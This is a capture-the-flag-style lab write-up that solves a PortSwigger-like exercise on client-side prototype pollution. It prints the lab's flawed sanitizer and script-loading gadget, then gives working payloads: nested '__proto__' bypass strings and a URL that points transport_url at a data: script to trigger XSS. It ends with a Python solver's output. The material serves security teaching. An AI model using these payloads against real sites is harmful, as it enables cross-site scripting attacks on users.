# Lab: Client-side prototype pollution via flawed sanitization

### Instructions

This lab is vulnerable to DOM XSS via client-side prototype pollution. Although the developers have implemented measures to prevent prototype pollution, these can be easily bypassed.

To solve the lab:

1. Find a source that you can use to add arbitrary properties to the global Object.prototype.

2. Identify a gadget property that allows you to execute arbitrary JavaScript.

3. Combine these to call alert().


### Solution

Trying to pollute `Object.prototype` with payloads like:

```
/?__proto__[foo]=bar
/?__proto__.foo=bar
/?constructor.prototype.foo=bar
```

Both fail.

Looking in sources we see the following script `searchLoggerFiltered`.


This script is using a function called `sanitizeKey`:

```js
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

function sanitizeKey(key) {
    let badProperties = ['constructor','__proto__','prototype'];
    for(let badProperty of badProperties) {
        key = key.replaceAll(badProperty, '');
    }
    return key;
}

window.addEventListener("load", searchLogger);
```

Here we see a blocklist of the strings "constructor", "__proto__" and "prototype" and replaces these strings with `''`.

But we should ba able to bypass this protection with something like:

```
/?__pro__proto__to__[foo]=bar
```

And we can confirm this worked in the console:

```
Object.prototype
Object { foo: "bar", … }
```

In the code we see that no `transport_url` property is set for the config object.

Let's update our payload to:

```
https://0aeb00fa035730718130494c00fb00e0.web-security-academy.net/?__pro__proto__to__[transport_url]=data:,alert(1);
```

Which throws an alert and solves the lab.

### Python Solution

See `proto_04.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_04_client-side_prototype_pollution_via_flawed_sanitization]
└─$ python proto_04.py https://0a36002e03c561a681a60cba0046009e.web-security-academy.net/
[*] Performing prototype pollution to DOM XSS alert
[+] Lab solved!
```